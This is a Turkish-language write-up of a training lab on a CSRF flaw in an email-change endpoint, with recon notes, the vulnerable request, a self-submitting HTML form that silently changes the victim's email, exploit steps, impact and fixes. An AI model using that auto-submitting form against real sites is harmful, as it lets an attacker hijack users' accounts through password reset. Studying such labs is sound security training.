---
title: "Hiçbir savunması olmayan CSRF zafiyeti (e-posta değiştirme)"
description: "CSRF, aşağıdaki koşulların hepsi sağlandığında çalışır:"
---

## Laboratuvar Açıklaması

Bu laboratuvar, bir e-posta değiştirme işlevinde CSRF zafiyeti içeriyor. Uç nokta, çerez tabanlı oturum yönetimiyle
durum değiştiren bir işlem yapıyor ve etkili hiçbir CSRF savunması içermiyor.

Hedef: kurban kullanıcıyı, hesabının e-posta adresini değiştiren sahte bir isteği göndermeye kandırmak.

## Genel bakış (neler oluyor)

CSRF, aşağıdaki koşulların hepsi sağlandığında çalışır:

- **İlgili bir işlem** vardır (burada: hesabın e-postasını değiştirmek).
- Uygulama **çerez tabanlı oturumlara** dayanır.
- İstek, saldırganın bilemeyeceği veya üretemeyeceği **tahmin edilemez bir parametre içermez**.

Bu laboratuvarda e-posta değiştirme isteği yalnızca bir `email` parametresi gerektiriyor. CSRF token’ı yok, parolanın yeniden
girilmesi yok ve isteğe bağlı başka bir gizli değer yok. Bu da kötü niyetli bir sayfanın isteği önceden tamamen oluşturabileceği anlamına geliyor.

## 1) Keşif ve Bulgular

Verilen `wiener:peter` hesabıyla giriş yaptım ve e-posta değiştirme işlevini test ettim. İsteği Burp’te inceleyerek
şunları doğruladım:

- İşlem `POST /my-account/change-email` üzerinden yapılıyor.
- İstek **hiçbir CSRF token’ı** veya tahmin edilemez başka bir doğrulama parametresi içermiyor.
- Uygulama kullanıcıyı **yalnızca oturum çerezi üzerinden** tanıyor.

Bu gözlemler birlikte CSRF’in klasik ön koşullarını doğruluyor.

### Örnek zafiyetli istek

```http
POST /my-account/change-email HTTP/1.1
Host: <LAB-ID>.web-security-academy.net
Cookie: session=<victim_session_cookie>
Content-Type: application/x-www-form-urlencoded

email=<new_email_here>
```

Uygulama, bu isteğin kurbanın bilerek kullandığı meşru bir sayfadan gelip gelmediğini doğrulamıyor.

## 2) Silahlandırma (PoC)

Kurban oturum açmışsa tarayıcı, siteler arası bir isteğe kurbanın çerezlerini otomatik olarak ekleyebilir. Bu da başka bir
kaynakta (origin) barındırılan kötü niyetli bir HTML formuyla kurbanın e-posta adresini değiştirmeyi mümkün kılar.

Laboratuvarın Exploit Server’ını kullanarak kendiliğinden gönderilen bir kavram kanıtı sayfası hazırladım:

```html
<html>
  <body>
    <h1>You are being hacked... Please wait!</h1>
    <form action="https://<LAB-ID>.web-security-academy.net/my-account/change-email" method="POST">
      <input type="hidden" name="email" value="pwned@hacker.com" />
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>
```

### Bu basit PoC neden yeterli

Saldırganın yanıtı okumasına gerek yok. Yalnızca kurbanın tarayıcısının, kurbanın kimliği doğrulanmış oturum çerezi
eklenmiş hâlde sahte isteği **göndermesi** yeterli. Sunucu çereze güveniyor ve hiçbir CSRF doğrulaması yapmıyorsa,
durum değiştiren işlem başarılı olur.

## 3) İstismar

Exploit Server’da:

1. PoC’yi `Body` alanına yapıştırın.
2. `Store` düğmesine tıklayın.
3. `Deliver exploit to victim` düğmesine tıklayın.

Kurban botu istismar sayfasını ziyaret ettiğinde form arka planda kendiliğinden gönderilir ve sahte
`POST /my-account/change-email` isteğini yollar.

## Kanıt (sıralı)

1) İstismar HTML’i hazırlanıp Exploit Server’da saklanıyor:

![Exploit Server PoC](../../assets/imported/ps-csrf-change-email-no-token/01-exploit-server-poc.png)

2) Gönderimden sonra hesap sayfası e-posta adresinin başarıyla değiştiğini gösteriyor:

![Hesap e-postası değişti](../../assets/imported/ps-csrf-change-email-no-token/02-my-account-email-changed.png)

3) Burp, `/my-account/change-email` adresine gönderilen zafiyetli durum değiştirici isteği doğruluyor:

![Burp e-posta değiştirme isteği](../../assets/imported/ps-csrf-change-email-no-token/03-burp-change-email-request.png)

## Etki

- Kurbanın hesap e-postası saldırganın kontrol ettiği bir adresle değiştirilebilir.
- Bu, parola sıfırlama veya ilgili kurtarma akışları üzerinden hesap ele geçirmeye olanak tanıyabilir.
- CSRF savunması olmayan benzer her durum değiştirici işlev aynı şekilde istismar edilebilir.

## Öneri (Çözüm)

Birincil çözümler:

- Durum değiştiren tüm uç noktalarda **CSRF token’ları** uygulayın.
- Derinlemesine savunma olarak isteğin **Origin** ve/veya **Referer** değerini doğrulayın.

Sıkılaştırma:

- Uygun yerlerde çerez korumaları kullanın: `SameSite=Lax/Strict`, `Secure`, `HttpOnly`.
- Parola veya e-posta değişikliği gibi özellikle hassas işlemler için **yeniden kimlik doğrulama** veya ek onay
  isteyin.

## Düzeltme nasıl test edilir

- Exploit Server PoC’sini yeniden çalıştırın ve isteğin reddedildiğini doğrulayın.
- CSRF token’ını kaldırın veya değiştirin ve işlemin yine başarısız olduğunu doğrulayın.
- İstek uygulama içindeki meşru bir form gönderiminden gelmedikçe e-postanın değişmediğini kontrol edin.
